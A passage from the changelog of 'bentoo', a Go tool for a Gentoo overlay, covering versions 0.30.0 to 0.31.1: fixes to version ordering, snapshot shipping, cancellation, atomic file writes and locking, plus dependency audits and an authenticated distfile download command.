- **A `~name` distdir or distfiles-cache path is refused, not misread.**
  `~alice/distfiles` was expanded to `$HOME/alice/distfiles`, a directory under
  the *current* user's home. Only `~` and `~/…` are expanded now. A distdir in
  the `~name` form fails and names the path; a cache path in that form skips
  prepopulation, as a missing cache already does.
- **A bump whose auxiliary value could not be resolved is held, not shipped
  stale.** When a package declares `aux_pattern` or `commit_sha_path` and that
  value cannot be fetched or captured, the check used to queue the bump anyway,
  and the new ebuild shipped the previous release's `MY_BUILD` or `BUILD_ID`.
  The check now records the cause and leaves the pending list alone. The value
  is fetched again on the next check, so the bump goes through on its own once
  upstream serves it.

- **Versions are now ordered by PMS §3.3, so distinct versions no longer compare
  equal.** The comparison dropped the trailing letter, ranked only the first
  suffix and padded numeric components with zeros: `1.1.1w` and `1.1.1v`,
  `1.0_rc1_p1` and `1.0_rc1`, `1.0.0` and `1.0` all read as one version, and
  `1.01` read as `1.1`. Every number is now compared at any length, so large
  date stamps no longer collapse either.

  `overlay compare`, baseline selection and autoupdate may therefore report a
  different newest version for such pairs — a package once shown as up to date
  can now show as outdated. A string that fails the version grammar now orders
  below every real version instead of being read as a near-zero one.

- **`bentoo snapshot run` ships through `archive` and `restic` again.** Both
  engines returned a snapshot without its path, so the ship ran
  `btrfs send ""` or bound-mounted an empty path and failed on every run. The
  path is now carried from snapper and btrbk, and a snapshot neither engine can
  identify is refused before anything runs.
- **An `ssh` ship under the snapper engine is refused instead of reporting a
  success that sent nothing.** Only btrbk sends to ssh targets; the config is
  now rejected with a message pointing at `archive` or `restic`.
- **A restic snapshot mount is never deleted while it may still be mounted.**
  The cleanup ignored a failed unmount and then removed the mountpoint
  recursively, walking into the snapshot. It now leaves the directory in place
  when the unmount fails, and removes it only after a successful one.
- **The archive ship streams instead of holding each stage in memory.** A
  multi-GB `btrfs send` was held in RAM about twice. The stages are now
  connected by pipes, and a failed upload removes the partial object it left.
  Restore still waits for the download and decompression to succeed before
  `btrfs receive` starts, so a failed download leaves no partial subvolume.
- **A half-written bentoo block no longer eats `/etc/portage/bashrc`.** A begin
  marker with no end marker made install and uninstall drop every line after
  it, or the whole file. Both now stop with an error naming the file and how
  to repair the block.
- **An SMTP server that stops answering no longer hangs the timer-driven run.**
  Sending a notification is bounded at 15 s and stops when the run is
  cancelled; the error names the step and the server, never the password or
  the message.

- **Ctrl+C stops the whole run, not just the process bentoo started.** Only
  the direct child was killed, while `pkgdev manifest`, the build's `ebuild`,
  the `claude` CLI and every `git` call left descendants holding the output
  pipe, so the run kept waiting — for a download, a compile of hours, or
  forever on a stalled `git push`. A cancel now sends SIGTERM to the child and
  everything it started, then SIGKILL 5 s later, and the run returns within
  6 s. SIGHUP, from a closed terminal, now cancels like SIGINT and SIGTERM.
- **A cancelled build says it was interrupted.** A privileged compile stopped
  by a cancel is no longer reported as a compile failure and no longer starts
  the LLM build fixer; its partial log is still kept. The `sudo` password prompt
  keeps working, and if the stop cannot reach the privileged build, the error
  names its process and says it may still be running.
- **The distfile lock wait stops on cancel** instead of waiting up to 2
  minutes, and `overlay analyze` stops starting new packages once cancelled,
  runs at most 3 at a time, and records a package that panics instead of
  crashing.
- **Captured child output keeps its last 64 KiB**, with a line saying how much
  was dropped, so a noisy failure no longer produces an unbounded error
  message. Build verdicts and retained logs still read the whole transcript.

- **A crash no longer leaves a truncated ebuild, registry or state file.**
  `cache.json`, `pending.json`, `analysis_cache.json`, `packages.toml` and the
  commit-hash and aux-variable substitutions in an ebuild are now written to a
  synced temporary file beside the target and renamed into place, and the
  directory is synced after the rename. A killed run leaves the previous file
  intact; its dot-prefixed temporary is removed by the next
  `bentoo overlay autoupdate` run that writes the overlay (every mode but
  `--list` and `--lint` without `--fix`). The file's mode is now set before the
  rename, so on a filesystem that refuses `chmod` (some network, FUSE or
  read-only mounts) saving these files fails with an error naming the file,
  where the cache, pending and analysis-cache saves used to warn and go on.
- **Copying or promoting an ebuild never overwrites one.** The new ebuild is
  published through a hard link that fails if anything already sits at its name,
  including a file created after the existence check or a dangling symlink, so
  the existing file is left untouched and no partial ebuild is left behind. A
  copied ebuild keeps the source ebuild's mode instead of one chosen by the umask.
- **Two runs no longer erase each other's cache and pending entries.** Each save
  of the three state files holds a lock in the config directory, re-reads the
  file and merges it key by key: an entry this run added, changed or deleted wins,
  and every other entry keeps what is on disk.
- **One `bentoo overlay autoupdate` run per overlay.** Every mode that writes the
  overlay or its registry holds `<overlay>/.autoupdate.bentoo-lock`; a second run
  waits up to 2 minutes and then exits 1 naming the lock and the holder's PID.
  The lock file is removed on every exit, whatever the exit code; a lock left by
  a killed run is reclaimed at once. A symlink, FIFO or directory planted at a
  lock's name is refused instead of followed. `--list` and `--lint` without
  `--fix` take no lock.
- **The registry keeps its mode.** `overlay analyze` and the registry fixer's
  restore no longer turn a `0644` `packages.toml` into `0600` under a restrictive
  umask; a new registry is created `0644`.
- **`bentoo overlay add` never stages bentoo's scratch files**, so a leftover
  temporary or lock file cannot be committed.
- **The distdir writability probe no longer follows a symlink** planted at its
  probe name; it reports the distdir as not writable instead of truncating the
  link's target.

- **`overlay compare` now says why an upstream lookup failed.** A package whose
  lookup failed used to read `error` and "the comparison failed, so nothing is
  known about how the two versions relate", whether GitHub rate-limited the
  run, rejected the token or the network dropped. The row's reason now names a
  cause and carries the error text:
  `the upstream lookup failed (rate-limited): API rate limit exceeded: …`. The
  causes are `rate-limited`, `auth`, `network`, `not found upstream` and
  `other`. The status word is still `error`, and no verdict or count changes.
  Before the text is recorded, the token the run resolved is replaced with
  `***`.
- **A failed AI review now says why.** A row whose review failed is marked
  `[reading failed: <cause>]` instead of the bare `[reading failed]`. The cause
  is one of `timed out`, `could not start`, `exited non-zero`,
  `empty or unusable reply`, `cancelled`, `ebuild unreadable` or `other`. The
  note about unread comparisons now ends with the counts per cause, for example
  "3 timed out, 1 could not start". So does the realignment summary, for example
  "(2 timed out, 1 empty or unusable reply)". A row whose review failed with no
  recorded cause still shows the bare marker. `reading` keeps its four values,
  and every `claude` failure sentence stays word for word the same.
- **A GitHub or GitLab HTTP 401 can now be told apart from other API errors.**
  It still matches the generic API error, as before, so nothing that already
  handled it changes. It now also matches a new "authentication rejected"
  error, and that is what `overlay compare` reports as `auth`.
  Known limit: GitHub answers a permission problem with 403, and every 403 is
  still read as a rate limit, so a permission 403 reads `rate-limited`. The
  error text next to it shows an empty reset time.
- **`overlay diff` recognises git's "differences found" exit status even when it
  arrives wrapped.** It is now read with `errors.As` instead of a type
  assertion. Nothing visible changes today, since the error reaches the check
  unwrapped.

- **`overlay manifest` is now cancelled cleanly by SIGHUP.** It stopped
  cleanly on SIGINT and SIGTERM, but SIGHUP (a closed terminal) killed it
  mid-run. SIGHUP now cancels it like the other two, and it exits `1`.

### Changed

- **Failure messages now go to stderr; report rows stay on stdout.** The
  refusals and failures of `overlay prune`, `overlay autoupdate
  --mark-auto-disabled`, `overlay validate`, `overlay autoupdate --lint --fix`,
  the registry update after `overlay autoupdate --check`, `overlay staged
  clean`, `overlay compare --realign` and `overlay analyze --all` — 23
  messages, with the hint lines printed beside them — used to be written to
  stdout. The
  failure messages of these commands now go to stderr, so a script that reads
  stdout gets only the report; a row or count inside a report stays on stdout.
- **A second signal now terminates a cancellable command immediately.** A
  command that stops cleanly on `Ctrl+C` (SIGINT, SIGTERM or SIGHUP) used to
  swallow a second signal while it wound down; the second one now ends the
  process at once. The first signal behaves as before (apart from SIGHUP at
  `overlay manifest`, under Fixed).
- **Exit codes and first-signal behaviour are unchanged.** Every command exits
  with the same code as before in every situation, and the first signal is
  handled as before: one `Ctrl+C` at the `overlay commit` and `overlay analyze`
  confirmation prompts still ends the command. The README's "Exit codes"
  section now documents the whole contract — success, failure, usage error,
  `overlay validate`'s `1`/`2`/`130`, the batch `0`/`1`/`2` of `overlay
  autoupdate --check` and `overlay analyze --all`, and what each cancellable
  command does when interrupted. `notice new` and `notice revise` are
  cancellable too: a first interrupt while the editor is open stops it, writes
  nothing and exits `1`, as before; a second one now terminates them at once.

- **`make lint` runs exactly what the CI Lint job runs.** It builds
  golangci-lint v2.13.2 (the CI pin; `make lint-pin-check` fails if the two
  drift) and lints the default, `chromedp` and `playwright` builds. Every `make`
  target now runs the Go toolchain `go.mod` names, as CI does. The lint set adds
  gofmt/goimports, errorlint, usetesting, tparallel, forbidigo (no `fmt.Print`
  in library packages) and a strict nolintlint, and gosec now checks G304,
  G703 and G704 everywhere. `make clean` also removes `cov.out`, `coverage*.out`
  and the `bentoo` binary. Pre-commit pins gitleaks by commit and adds gofmt and
  `go vet` hooks.

- **Error causes stay reachable.** Library errors that formatted their cause
  with `%v` now wrap it, so `errors.Is` and `errors.As` see the cause (a Claude
  run's context error, an LLM request's `*url.Error`, an `fs` or `json` error)
  under the same sentinel as before. When a failed manifest was followed by a
  failed or skipped LLM fix, the manifest failure is now the error's cause and
  the fix attempt's error is only context in its text; it used to be the other
  way round. The message text is unchanged apart from that order.

- **`make test` and `make coverage` run with the race detector in random
  order**, as the CI test job now does. A failing run prints
  `-test.shuffle <seed>`, and `make test SHUFFLE=<seed>` replays that order.
  `make fuzz` runs every fuzz target for `FUZZTIME` each (default 30s).

- **A tool the agent was refused is now named in the failure.** When a fixer
  or the bump reviewer fails, the error ends with `refused tools:` and the
  refused tools — `WebFetch(<host>)` for a fetch, the bare name otherwise —
  and never the refused call's input. When a manifest or registry fix
  "succeeds" but its re-check fails, the "still failed" / "still failing after
  fix" message adds `(agent was refused: …)`. Nothing retries with wider
  permissions, and no setting widens an agent's tools, hosts or paths.

- **`HTTP_PROXY`, `HTTPS_PROXY` and `NO_PROXY` are honoured** by every client
  built on the shared transport, including the GitHub and GitLab providers,
  which used to connect directly.
- **A server that accepts a connection but sends no response headers within
  30 s** now ends the attempt as a timeout; the autoupdate client retries it
  like any other timeout. A larger
  `http_timeout` raises this wait with it, and the Ollama client waits up to
  its full 120 s for a non-streaming reply.

- **git calls are time-bounded:** 5 minutes for network operations (push,
  fetch, clone, the provider's update) and 1 minute for local ones, with an
  error that names the operation and the bound. A provider clone may now take
  5 minutes instead of 2.

### Documentation

- **`SECURITY.md` now states the boundary the code enforces.** It listed 0.11.x
  as the supported version and claimed that only secret paths ever reached a
  subprocess, while every agent inherited the values. It now lists 0.32.x,
  says which environment an agent receives and that other subprocesses
  (`pkgdev`, `git`, `ebuild`) still inherit bentoo's, and gains an "LLM Agents"
  section: each agent's tools and directory scope, the denied secrets paths,
  the WebFetch host rule, the pinned settings, and the residual risk that
  permission rules do not confine a program such as `pkgdev` run by the agent.

## [0.31.1] - 2026-09-22

A maintenance release: dependency updates, one piece of source hygiene, and the
CI lint pin caught up. Nothing a user drives changed — see the rendering note
below for why that is a measurement rather than a hope.

### Security

- **A literal U+202E RIGHT-TO-LEFT OVERRIDE lived in the source, as the value of
  the constant that exists to reject it.**
  `internal/common/provider/gitclone_validators.go` defined
  `const rtlOverride = '<the character itself>'`. It is invisible, so review
  never showed it, and it reorders the rendering of any diff that touches the
  line — the [Trojan Source](https://trojansource.codes/) trick the constant
  defends against. Now spelled `'\u202e'`: identical rune, no behaviour change,
  and `gitclone_test.go` had always used the escape form, so the two halves of
  the same defence now agree.

  **This was never a vulnerability.** The validator has always rejected U+202E
  at `gitclone_validators.go:174` and tests cover it. What shipped was an
  invisible control character in a file humans are expected to read. A repo-wide
  sweep for U+202A–202E, U+2066–2069, U+200E, U+200F and U+061C across every
  `*.go` now comes back empty.

  No CI check could have caught it at the time: gosec's G116 arrived after the
  v2.1.6 the lint job pinned. That gap is closed in this release, so a
  recurrence would now fail CI.

- **Three modules were bumped inside the release quarantine, as a deliberate
  override.** `charmbracelet/x/exp/teatest` and `.../golden` at 63 hours old,
  `golang.org/x/telemetry` at 23 — against the 7-day `cooldown` in
  `.github/dependabot.yml`. Ages read from the proxy's own timestamps, not from
  the date inside the pseudo-version, which looks older than the quarantine
  clock actually is.

  The quarantine's value is that someone else finds the hijack first, so waiving
  it means reading the upstream diffs yourself. `charmbracelet/x`
  `3986e9119cf9..53e2afe73ae5` is two commits touching **one** file,
  `powernap/pkg/config/lsps.json`, with nothing under `exp/` at all — making the
  teatest/golden bump a no-op, byte-identical content under a new
  pseudo-version. `golang/telemetry` `4bcc4b2ee518..bdcd072333a6` is three files
  of regenerated config by `gobot@golang.org` plus a pkgsite counter.

  None of the three reaches the shipped binary: `x/telemetry` arrives only
  through `golang.org/x/vuln/cmd/govulncheck` (the `tool` directive), and
  teatest and golden are test-only. Precedent for the override and for cutting
  it as a patch is 0.30.2.

- **A direct dependency had never been proposed by Dependabot, and only the
  absence of a PR recorded it.** `github.com/chromedp/cdproto` sat five weeks
  behind — pinned 2026-08-04 against a 2026-09-12 upstream — with
  `gh pr list --state all --search cdproto` empty across the entire repo
  history. It carries no semver tag (`@v/list` answers empty), which looks like
  the same resolver trap already documented for the `charmbracelet/x/exp` pair,
  but that is inferred from the missing PR rather than read from an update-job
  log, and those logs are UI-only. The cooldown (the candidate was 10 days old)
  and `open-pull-requests-limit` (5 of 10 in use) were both ruled out by
  measurement.

  Bumped by hand and documented in `.github/dependabot.yml`, deliberately **not**
  added to `ignore:` — ignoring it would cause the silence rather than record it.
  It is compiled only into the chromedp-tagged build, where
  `go list -deps -tags chromedp ./cmd/bentoo` links 58 of its packages; the
  default build that `make build` produces links none.

- **The chain carries no advisory.** govulncheck is clean under the pinned
  `go1.26.8` rather than merely under the newer local toolchain — different
  questions, because govulncheck judges the stdlib of whichever toolchain runs
  it. osv-scanner at v2.6.0 (the exact pin the workflow now uses), trivy,
  gitleaks over 450 commits and zizmor are clean too; `go mod verify` passes and
  `go mod tidy -diff` is empty. GitHub reports no open Dependabot or code
  scanning alert.

### Fixed

- **Two comments in `internal/autoupdate/validate/stage.go` pointed at the wrong
  code, and had for some time.** They anchored to `applier.go:471` for the mode
  the applier gives its `logs/` directory and to `applier.go:953` for
  `copyEbuild` refusing an existing destination. Neither line held that code any
  more: 471 is `WithApplierContext` and 953 is a `ValidationSourceStaged`
  assignment. Both now name identifiers instead — `NewApplier`'s
  `os.MkdirAll(applier.logsDir, 0o750)` and `(*Applier).copyEbuild` — which
  survive every edit above them.

  Worth knowing how this surfaced, because the mechanism will repeat.
  `TestAnchorCitationsResolve` sweeps only the files the current story touched,
  derived from `git diff <storyBaseCommit>..HEAD`. `stage.go` entered that set
  only when the lint work above edited it, which pulled two long-standing
  anchors into scope. The guard also **skips itself** when the story base commit
  does not resolve — which is the case on CI's checkout — so it is a local-only
  gate, and a green CI never said anything about it either way.

### Changed

- **The CI lint pin moved from golangci-lint v2.1.6 to v2.13.2 — twelve minors —
  and ten findings had to be cleared before it could.** The old pin made a local
  run with a current binary report findings the job could not see, and it lives
  inside a `run:` script, where neither Dependabot ecosystem reads it, so nothing
  would ever have said it was stale. Moving such a pin is never a version bump:
  every check added in between becomes a CI failure first.

  Four were mechanical (`QF1012` → `fmt.Fprintf`, `reflect.Ptr` →
  `reflect.Pointer`). One was a false positive — `min()` already bounds both
  indexes, which gosec cannot see. Two were a deprecation that does not apply:
  `go/parser.ParseDir` is deprecated *because* it ignores build tags, which is
  exactly what a source-level assertion over every non-test file needs.

  Three were `G122` symlink-TOCTOU warnings on `filepath.WalkDir` callbacks,
  silenced on a stated threat model rather than waved away: all three already
  handle symlinks deliberately, and what remains is the residual race, winnable
  only by someone who can already write into the host's Portage repo or its
  fetched DISTDIR. The comment records that `os.Root` **is** a viable migration
  if that stops holding — each root is walked separately and `os.Root` carries
  `Lchown`, `Chmod`, `Lstat`, `Readlink` and `Symlink` as of Go 1.26 — so it is
  a decision to revisit, not a dead end.

  One detail worth carrying forward: `QF1012` had **seven** sites, not the three
  reported. `max-same-issues` defaults to 3, so a finding count is not a work
  estimate.

- **Rendering is provably unchanged, despite two of the bumps landing in
  rendering libraries.** `mattn/go-runewidth` v0.0.30 rewrote `Wrap` to measure
  grapheme clusters instead of runes, and `xo/terminfo` v1.2.0 carries parser and
  escaping fixes for older ncurses; both are linked into the default build. Every
  `*.golden` file in the repository is byte-identical to v0.31.0, so for
  everything the golden tests cover, output did not move.

- **Dependency updates.** `golang.org/x` group (`net` v0.59.0, `text` v0.42.0,
  `tools` v0.50.0, `vuln` v1.8.0, plus `telemetry`) — the first group PR since
  the `go` directive fix shipped in 0.30.1, which confirms that diagnosis on the
  first Monday that could test it. Also `mongo-driver` v1.17.10,
  `go-runewidth` v0.0.30, `xo/terminfo` v1.2.0 (which drops `golang.org/x/exp`
  from the module graph) and the `osv-scanner-action` at v2.6.0.

- **The `dependencies`, `go` and `ci` labels now exist.** `dependabot.yml` had
  declared them for some time; GitHub drops labels that do not exist, silently,
  so every Dependabot PR had arrived unlabelled.

## [0.31.0] - 2026-09-19

### Added
- **`bentoo distfile fetch <category/package>` — the gated download, for the
  person installing the package.** The authenticated fetch has existed since
  0.28, but only inside the sweep: `prefetchAuthDistfile` runs minutes before
  `pkgdev manifest` and nothing else could reach it. A user whose `emerge`
  stopped on a distfile no mirror may carry was therefore left with the manual
  route the ebuild's `pkg_nofetch` prints — open the vendor page, log in, save
  the file under exactly the right name, move it into `DISTDIR` — every step of
  which can land a file the Manifest then rejects.

  The new command performs the download the overlay already records, writing it
  into the host's own `DISTDIR` (asked of `portageq distdir`, never assumed)
  under exactly the name `fetch_filename` resolves to. It runs the same request,
  the same guards and the same writer as the sweep, so what a user fetches is
  what the Manifest was computed against. `--version` selects the version an
  older ebuild needs; `--distdir` overrides the destination. An atom matching
  two records (release lines, slots) is refused and both keys are named, rather
  than resolved to whichever one the map yielded first.

  `internal/autoupdate` gained one exported door for it — `FetchAuthDistfile`,
  with `ErrPackageNotInRegistry`, `ErrAmbiguousPackageKey` and `ErrNoAuthFetch`
  — deliberately not the spec type: the `[meta]` sub-schema is this package's
  own business and has changed twice, while "fetch the distfile this record
  describes" is the stable question a command can be built on.

- **A gated download can now be a two-step one, and the config says which.**
  Four `[meta]` keys describe what a vendor endpoint actually does:
  `fetch_body = "json"` sends the form as a JSON object instead of urlencoded
  (exactly the literals `true`/`false` become booleans; everything else stays a
  string, so a postcode is not silently turned into a number);
  `fetch_response = "url"` says the reply NAMES the file rather than being it,
  and the download is fetched from the address it returns; `fetch_content_type`
  and `fetch_min_bytes` state what the finished file must be.

  This is not speculative. Measured against Blackmagic's DaVinci Resolve
  endpoint on 2026-09-19, the reply to the registration form is **492 bytes of
  `text/plain`** holding a CloudFront URL whose signature expires in three
  hours; the file itself is 3.81 GiB of `application/zip` behind it. The old
  guard rejected only `text/html`, and the old writer rejected only zero bytes
  — so that 492-byte sentence would have been written as
  `DaVinci_Resolve_21.1_Linux.zip` and digested into a green Manifest. The
  guard is now stated as "a distfile is not text", which covers `text/plain`,
  JSON and XML, and names `fetch_response` as the fix.

- **An endpoint whose id changes every release is resolved at fetch time.**
  `fetch_id_url` + `fetch_id_pattern` (a regex with one capture group) look the
  per-release download id up in whatever catalogue the vendor publishes and
  substitute it into `{id}` in `fetch_url`. Baking that id into the record is
  correct exactly until the next bump, after which it serves the PREVIOUS
  version's installer under the new version's file name.

  `{version}` is substituted into the pattern **quoted** (`regexp.QuoteMeta`),
  because an unquoted `21.1` is a regex that matches `2101` just as happily,
  and a catalogue holding both answers with whichever comes first.

- **A redirect on the form leg is refused, and the error no longer lies.**
  A `301`/`302`/`303` makes every HTTP client reissue the `POST` as a `GET` and
  DROP the body, so the vendor receives a request carrying none of the form and
  answers with its login page. The failure used to be reported as a rejected
  serial — wrong in both fact and remedy. It is now reported as what it is,
  naming the address to point `fetch_url` at. `307`/`308` preserve the body and
  are still followed.

- **`fetch_form_env` keeps a registration form's personal fields out of the
  overlay.** A vendor that gates a download behind a *registration* form asks
  for a name, an e-mail, a telephone and an address, and `packages.toml` is
  committed to a public repository. The new key states the field names and, for
  each, the NAME of the variable holding the value, resolved at fetch time
  through the same chain as the serial. It is that pair generalised, and every
  value is resolved before the first request goes out, so a missing variable is
  named together with the field it belongs to.

  Resolved values are scrubbed from error text — the serial always, the rest
  once they are four characters or longer, because substituting a
  two-character value would blank out fragments of the message somebody needs
  and identifies nobody on its own. Combining the key with
  `fetch_method = "get"` is refused: a GET puts every field in the query
  string, where the vendor's log, every proxy and the operator's own shell
  history keep it.

- **`fetch_timeout` for records that download something large.** The budget
  covers the whole download and was a fixed five minutes, sized for a distfile
  of tens of megabytes. A 3.81 GiB archive needs better than 13 MB/s sustained
  to finish inside that, so a record that knows what it fetches can say so. The
  default is unchanged.

### Fixed
- **A fetched distfile is no longer written 0600.** `os.CreateTemp` makes the
  temporary file private and the atomic rename preserved it, which was
  invisible while the only caller was the sweep writing into a private distdir
  it owns. `bentoo distfile fetch` writes into the HOST's `DISTDIR`, and the
  process that reads a distfile at merge time is not the one that fetched it:
  under `FEATURES="userfetch userpriv"` Portage reads as uid `portage`, which
  cannot open a 0600 file. The merge then failed on a file that was present,
  complete and digest-correct. The mode is set on the temp file before the
  rename, so the final name never exists with the wrong bits.

### Changed
- **A `[meta]` authenticated fetch no longer has to carry a serial — but may not
  carry half of one.** `fetch_serial_env` and `fetch_serial_field` were both
  unconditionally required, which kept the authenticated path out of reach of
  every download gated by a form alone rather than by a credential. They are now
  optional AS A PAIR: neither is fine, one without the other is an error naming
  the missing half.

  The pair rule is not pedantry. A half-declared serial describes a request that
  cannot be built — an env var with no field to carry it, or a field with no
  value to put in it — and accepting it would submit the form WITHOUT the
  credential it was configured to carry. A gated endpoint answers that with its
  login page: a 200 response with a body, which reaches the writer rather than
  the error path. The existing HTML guard catches the common shape of that, but
  the guard is the second line of defence; refusing the impossible config is the
  first.

## [0.30.3] - 2026-09-15

### Fixed
- **A `--revivable` scan no longer ends in soft errors over entries that are
  exactly where they should be.** Every run closed with "revive scan completed
  with soft errors" naming three packages: `app-office/libreoffice` and
  `app-office/libreoffice-l10n` on the `testing` line upstream has not published
  yet, and `media-plugins/gst-plugins-mpeg2dec` on the odd line whose plugin
  upstream dropped in 1.29. All three records were correct; the scan was reading
  them wrong.

  The lookup has four outcomes and the scan handled two. Besides "ebuild
  present" and `ErrNoEbuildFound`, a `":slot"` or `series` filter that matches
  nothing yields `ErrSlotNotFound`/`ErrSeriesNotFound` — the package DIRECTORY
  is there, holding the ebuilds of another release line. Those landed in the
  catch-all meant for an unreadable directory.

  Such an entry is now skipped in silence, like the other two, because it is
  neither an orphan nor a fault. Reviving it would be the mistake the existing
  "present" skip exists to prevent: mpeg2dec on the odd line would have
  qualified — upstream 1.29.2 is above the 1.28.x ::gentoo carries — and the
  revive would have seeded an ebuild for a plugin that does not exist at that
  version, next to a sibling line that is already newer.

  Nothing stops being reported. A filter that genuinely is wrong is caught on
  the enabled path, where `CheckAll` surfaces the same sentinel and the
  reconciliation records it as `NoEbuild`; the revive scan only ever sees
  disabled entries, where a filter matching nothing is the decision already
  written in `disabled_by`. The skip also lands before the upstream fetch, so a
  scan spends three fewer requests saying nothing.

## [0.30.2] - 2026-09-11

### Security

- **The two `charmbracelet/x/exp` modules were bumped by hand, inside the
  release quarantine, as a deliberate override.** `teatest` and `golden` sit in
  the Dependabot `ignore` list — upstream publishes no semver tag, so the
  resolver walks up to `charmbracelet/x` v0.1.0 and answers
  `dependency_file_not_resolvable`. That exclusion also drops them out of the
  7-day `cooldown`, which is a Dependabot feature and nothing else: the two
  dependencies nobody automates are the two whose quarantine nothing enforces.
  The `v0.0.0-20260906004030-3986e9119cf9` snapshot was published
  `2026-09-06T00:40:30Z` and would have aged out `2026-09-13T00:40:30Z`; it was
  taken on 2026-09-11, roughly 25 hours early. Read the publish time with
  `go list -m -json <module>@<version> | jq -r .Time` — the date inside the
  pseudo-version looks older than the quarantine clock actually is.

  Both are test-only — `teatest` drives the TUI test, `golden` arrives through
  it, neither is linked into the binary — so the exposure is the test host, not
  anything that ships. Neither golden file needed regenerating:
  `TestModelGoldenFrame.golden` and `TestFullscreenSectionsGoldenFrame.golden`
  are byte-identical after the bump, which makes the standing note to regenerate
  them a check rather than a certainty.

- **The chain carries no advisory.** govulncheck is clean under the pinned
  `go1.26.8` and not merely under the newer local toolchain — the two are
  different questions, because govulncheck judges the stdlib of whichever
  toolchain runs it. osv-scanner 2.5.1 (the exact pin the workflow uses),
  gitleaks over 431 commits and zizmor are clean too; `go mod verify` passes and
  `go mod tidy -diff` is empty. The other pending updates — `cascadia` v1.3.5
  (quarantine cleared 2026-09-11), the 2026-09-08 `x/` releases (2026-09-15),
  `go-runewidth` v0.0.30 and `mongo-driver` v1.17.10 (2026-09-17) — are left for
  Dependabot.

- **The Monday of 2026-09-14 does not test the `golang-x` fix shipped in
  0.30.1, and its silence should not be read as a relapse.** The candidate `x/`
  releases were published 2026-09-08, so the cooldown clears them only on
  09-15, and no intermediate version exists for Dependabot to fall back to —
  each pinned version is the immediately preceding release. The first run that
  can confirm or refute the diagnosis is 2026-09-21.

## [0.30.1] - 2026-09-09

### Security

- **The `golang-x` Dependabot group had been silently dropping every update
  since 2026-08-24, and nothing reported it.** Dependabot kept running and kept
  opening PRs for everything else, so only the *absent* group PR recorded the
  stall — `golang.org/x/time` sat 21 days behind.

  The cause is the `go` directive. Every `golang.org/x` release from late August
  on declares `go 1.26.0` in its own go.mod, and Go ranks a bare `1.26` BELOW
  `1.26.0`; `go get` states it outright: `upgraded go 1.26 => 1.26.0`. Taking
  any of them required raising this module's directive, which Dependabot will
  not do, so it discarded the whole group without a word.

  Two likelier-looking explanations were wrong, and the note in
  `dependabot.yml` records both so they are not re-investigated. Cooldown was
  not blocking the group: #128 shipped `x/mod` v0.40.0 while v0.41.0 was still
  in quarantine, so per-dependency cooldown picks an older eligible version
  rather than holding the group. Nor was it the missing-semver-tag failure the
  two `charmbracelet/x/exp` entries already document: the same #128 bumped
  `x/telemetry`, which has no semver tag at all, without trouble.

- **The fix carried a security regression, and the `toolchain` line is what
  stops it.** `actions/setup-go` reads a patch-qualified `go` directive as an
  *exact* version, so `go 1.26.0` alone would have frozen CI on the unpatched
  1.26.0 while 1.26.8 is current — a downgrade arriving disguised as a
  dependency update. setup-go prefers `toolchain` when present; `act -j audit`
  confirms the runner installs Go 1.26.8. The pin needs a manual bump on each Go
  patch release, which is the cost of a `go` directive that now carries a patch
  component.

- **A reachable stdlib CVE no longer passes CI.** Excluding stdlib findings was
  sound while the directive read `go 1.26` and setup-go fetched the newest patch
  every run — the runner healed itself and there was nothing here to do. Pinning
  the toolchain ends that, so the Go version became this repo's to bump and the
  finding became actionable. Both counts now come from one jq helper
  parameterised on which side of the split to keep, so the two paths cannot
  drift, and each message names the file to change.

- **Six dependency bumps, none carrying an advisory.** `x/time` v0.16.0 (the
  only direct one), `x/sys` v0.48.0, `x/mod` v0.41.0, `x/sync` v0.23.0,
  `mattn/go-runewidth` v0.0.29 and `go-json-experiment/json` to its 2026-08-20
  snapshot. They were the updates outside the 7-day release quarantine when the
  chain was audited; `andybalholm/cascadia` v1.3.5 and the 2026-09-08 `x/`
  releases were published inside that window and are left for Dependabot, which
  can now see them again.

### Fixed

- **`make audit` never ran govulncheck, and said so in a line nobody read.** It
  probed `command -v govulncheck`, printed "govulncheck not installed, skipping
  vulnerability check" and exited 0 — so `make audit`, and `make check` through
  it, reported success while scanning nothing. The tool comes from the `tool`
  directive in go.mod, which places it inside the module rather than on PATH; it
  is reachable only as `go tool govulncheck`, exactly how `ci.yml` has always
  invoked it. The local target was the one lying, and the install hint it
  offered was for a tool the module already carries. The fallback is gone on
  purpose: the tool is a module dependency, so its absence is a broken checkout
  and should fail loudly rather than degrade to a green.

## [0.30.0] - 2026-09-07

### Changed
- **The review budget is a measured number now, not an inherited one.**
  `DefaultReviewTimeout` goes from 120 to 300 seconds. The old value was chosen
  by another story for a tool-free extraction path and never checked against the
  agentic round trip it ended up bounding.

  Measured 2026-09-06/07 over the maintainer's own overlay — 268 packages, 126
  invocations, budget lifted to 1800s so nothing was cut short. 122 succeeded, 4
  exited non-zero, none reached the deadline. The successful reviews spread from
  7.4s to 124.6s, with a median of 14.3s and a p99 of 112.0s.

  So 120s was wrong by 4.6 seconds on one review out of 122 — which is the worst
  kind of wrong, because a ceiling sitting just inside the distribution looks
  adequate and still takes the tail off. 300s is 2.4x the largest measured
  success and 2.7x the p99, and it stays finite on purpose: a review that
  genuinely hangs must still end.

  The constant's documentation carries the readings, the date and the machine,
  because nothing automated re-derives them. It also records what the
  measurement does NOT establish — the original five-of-five failure this story
  was opened for is not reproduced by it, and the duration log does not record
  which package an invocation belonged to, so the expensive population cannot be
  separated back out. Raising the number further to cover an unmeasured case
  would reintroduce exactly the unmeasured constant this story removed.

- **Comments no longer state a budget the configuration can change.** Four
  in-tree comments restated `120s` away from the constant that defines it, and
  one of them had already become false when the budget started reaching the
  client. Each now names where the budget comes from instead of what it is.

### Added
- **The review budget is configurable, and for the first time it is connected.**
  `autoupdate.review.timeout` (an integer of seconds, default 300) sets the
  deadline one `overlay compare` divergence review runs under, documented in
  `config.example.yaml` alongside `cache_ttl` and `http_timeout`.

  The option it feeds was never the missing piece: `WithClaudeCodeTimeout` and
  the client's `timeout` field both already existed. What was missing is that
  `newClaudeAsker` never passed the option — so every review this tool has ever
  run used the package default, and no configuration could have changed it. The
  budget now travels through the one construction seam the divergence and
  realignment reviews already share.

  The key is nested under `autoupdate` rather than given a top-level block of
  its own, which is semantically off by one command and deliberate: the strict
  config probe mirrors top-level keys by hand and nothing tests that mirror, so
  a new top-level key would print `field <key> not found in type
  config.probeConfig` to stderr on every command. Nesting inherits the mirror.
  An absent block, a half-written block and a nil pointer all resolve to the
  documented default.

- **Every `claude` invocation records what it cost.** `run` emits one line per
  invocation carrying the outcome and the wall-clock time it took, for every
  outcome including success. A budget cannot be set from the failures alone —
  those are precisely the runs that hit the ceiling — so the successful
